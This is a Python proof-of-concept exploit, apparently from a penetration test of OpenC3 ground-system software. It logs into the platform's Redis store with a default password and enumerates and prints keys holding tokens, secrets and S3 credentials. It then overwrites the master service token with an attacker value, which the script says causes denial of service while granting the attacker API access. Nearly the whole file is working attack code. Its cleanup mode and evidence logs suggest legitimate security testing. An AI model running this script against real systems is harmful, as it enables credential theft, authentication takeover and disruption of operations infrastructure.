#!/usr/bin/env python3
"""
POC-14 (C-09 補充): Redis OPENC3__TOKEN Permanent Key Tampering
POC-14 (C-09 補充): Redis OPENC3__TOKEN 永久 Key 竄改

Target: openc3-redis (port 6379)
        Key: OPENC3__TOKEN  (OpenC3 master service authentication token)

MITRE ATT&CK:
  T1565.001 (Stored Data Manipulation)
  T1556     (Modify Authentication Process)
  T1098     (Account Manipulation)
SPARTA v3.1:
  PER-0002.06 (Modify On-Board Values — Authentication Token)
  IA-0007.02  (Compromise Ground System — Token Replay)

Background
----------
poc_01 demonstrated CONFIG REWRITE persistence (modifying Redis server
config). This PoC targets a different, higher-impact key:

  OPENC3__TOKEN  — The master bearer token that OpenC3 services use to
                   authenticate ALL internal API calls between components
                   (cmd-tlm-api, script-runner-api, operator, init).

It is set once on first startup (via openc3-cosmos-init) and persisted
in Redis forever. Any user with Redis `+@write allkeys` can overwrite
it.

The attack path:
  1. Connect as `openc3` user (OPENC3_REDIS_PASSWORD — plaintext in .env)
  2. Read the current OPENC3__TOKEN value and all related auth keys
  3. Replace OPENC3__TOKEN with an attacker-controlled value
  4. All subsequent inter-service calls from the REAL services will use
     the OLD token and begin to fail (denial-of-service)
  5. The attacker uses the NEW token to authenticate to the APIs

Also targets:
  OPENC3__SUPER_SECRET  (internal microservice auth)
  OPENC3__SCHEMA_*      (cached schema, can cause parser confusion)
  OPENC3_SECRET_ACCESS_KEY_* (S3 credentials stored in Redis)

Usage
-----
  python3 poc_14_redis_token_tampering.py \\
      --redis-host 127.0.0.1 --redis-user openc3 \\
      --redis-password openc3password

  python3 poc_14_redis_token_tampering.py --mode cleanup \\
      --redis-host 127.0.0.1 --redis-user openc3 \\
      --redis-password openc3password
"""

import argparse, json, os, secrets
from datetime import datetime
from pathlib import Path

try:
    import redis as redislib
except ImportError:
    import sys; print("[!] pip install redis", file=sys.stderr); sys.exit(1)


def log(msg, ev):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"; print(line); ev.append(line)


BACKUP_PREFIX = "poc14:backup:"
TARGET_KEYS_PATTERNS = [
    "OPENC3__TOKEN*",
    "OPENC3__SUPER*",
    "OPENC3_SECRET_*",
    "OPENC3__SCHEMA_*",
    "*password*",
    "*secret*",
    "*token*",
]
FAKE_TOKEN = "poc14_" + secrets.token_urlsafe(32)


def connect(host, port, user, password):
    r = redislib.Redis(host=host, port=port, username=user,
                       password=password, decode_responses=True,
                       socket_timeout=6)
    try: r.ping()
    except redislib.exceptions.ResponseError: pass  # NOAUTH is ok
    return r


def phase_a_enumerate(r, evidence, ev) -> list[str]:
    """Scan for all OPENC3 auth-related keys."""
    log("=" * 60, ev)
    log("PHASE A — Enumerate auth keys", ev)
    log("=" * 60, ev)
    found = []
    for pattern in TARGET_KEYS_PATTERNS:
        try:
            for k in r.scan_iter(match=pattern, count=500):
                if k in found: continue
                found.append(k)
                try:
                    t = r.type(k)
                    v = r.get(k) if t == "string" else f"<type={t}>"
                    log(f"  [{t:6}] {k} = {str(v)[:80]}", ev)
                except Exception as ex:
                    log(f"  [err] {k}: {ex}", ev)
        except Exception as ex:
            log(f"[-] scan {pattern}: {ex}", ev)
    evidence["found_keys"] = found
    return found


def phase_b_backup(r, keys, evidence, ev):
    """Back up current values under poc14:backup: namespace."""
    log("\n" + "=" * 60, ev)
    log("PHASE B — Backup original values", ev)
    log("=" * 60, ev)
    backed = {}
    for k in keys:
        try:
            if r.type(k) == "string":
                v = r.get(k)
                bk = BACKUP_PREFIX + k
                r.set(bk, v or "")
                backed[k] = v
                log(f"[+] backup  {k} -> {bk}", ev)
        except Exception as ex:
            log(f"[-] backup {k}: {ex}", ev)
    evidence["backup_keys"] = list(backed.keys())
    return backed


def phase_c_tamper(r, backed, evidence, ev):
    """Overwrite OPENC3__TOKEN (and similar) with attacker value."""
    log("\n" + "=" * 60, ev)
    log("PHASE C — Tamper auth tokens", ev)
    log("=" * 60, ev)
    tampered = {}
    for k, orig in backed.items():
        k_upper = k.upper()
        if ("TOKEN" in k_upper or "SUPER_SECRET" in k_upper
                or "SERVICE_PASSWORD" in k_upper):
            new_val = FAKE_TOKEN + "_" + k
            try:
                r.set(k, new_val)
                log(f"[+] SET {k}", ev)
                log(f"    old = {str(orig)[:60]}", ev)
                log(f"    new = {new_val[:60]}", ev)
                tampered[k] = {"old": orig, "new": new_val}
            except Exception as ex:
                log(f"[-] SET {k}: {ex}", ev)
    evidence["tampered"] = tampered
    if tampered:
        log("\n[impact] All inter-service API calls will now fail because",
            ev)
        log("  the running containers cache the old token. New calls from",
            ev)
        log("  attacker using the NEW token will be accepted.", ev)


def phase_d_verify(r, evidence, ev):
    """Read back to confirm tampering persisted."""
    log("\n" + "=" * 60, ev)
    log("PHASE D — Verify tampering persisted", ev)
    log("=" * 60, ev)
    for k, info in evidence.get("tampered", {}).items():
        try:
            current = r.get(k)
            match = current == info["new"]
            log(f"[{'OK' if match else 'FAIL'}] {k} = {str(current)[:60]}",
                ev)
        except Exception as ex:
            log(f"[-] {k}: {ex}", ev)


def cleanup(r, ev):
    log("=" * 60, ev)
    log("CLEANUP — Restore original values", ev)
    log("=" * 60, ev)
    restored = 0
    for bk in list(r.scan_iter(match=f"{BACKUP_PREFIX}*", count=500)):
        orig_key = bk[len(BACKUP_PREFIX):]
        try:
            v = r.get(bk)
            r.set(orig_key, v or "")
            r.delete(bk)
            log(f"[+] restored {orig_key}", ev)
            restored += 1
        except Exception as ex:
            log(f"[-] restore {orig_key}: {ex}", ev)
    log(f"[+] restored {restored} keys", ev)


def main():
    ap = argparse.ArgumentParser(
        description="POC-14 — OPENC3__TOKEN tampering (C-09 supplement)")
    ap.add_argument("--redis-host", default="localhost")
    ap.add_argument("--redis-port", type=int, default=6379)
    ap.add_argument("--redis-user", default="openc3")
    ap.add_argument("--redis-password", default="openc3password")
    ap.add_argument("--mode", choices=["attack", "cleanup"], default="attack")
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    out_dir = Path(args.output_dir); out_dir.mkdir(parents=True, exist_ok=True)
    ev, evidence = [], {
        "poc_id": "POC-14", "finding_id": "C-09",
        "name": "OPENC3__TOKEN permanent key tampering",
        "mitre": ["T1565.001", "T1556", "T1098"],
        "sparta": ["PER-0002.06", "IA-0007.02"],
        "started": datetime.now().isoformat(),
        "fake_token_prefix": FAKE_TOKEN[:16],
    }

    log("POC-14 (C-09) — Redis OPENC3__TOKEN tampering", ev)
    r = connect(args.redis_host, args.redis_port,
                args.redis_user, args.redis_password)

    if args.mode == "cleanup":
        cleanup(r, ev)
        evidence["success"] = True
    else:
        keys = phase_a_enumerate(r, evidence, ev)
        backed = phase_b_backup(r, keys, evidence, ev)
        phase_c_tamper(r, backed, evidence, ev)
        phase_d_verify(r, evidence, ev)
        evidence["success"] = bool(evidence.get("tampered"))

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = out_dir / f"poc_14_result_{ts}.json"
    evidence["log"] = ev
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False))
    print(f"\n[EVIDENCE] {out}")

if __name__ == "__main__":
    main()
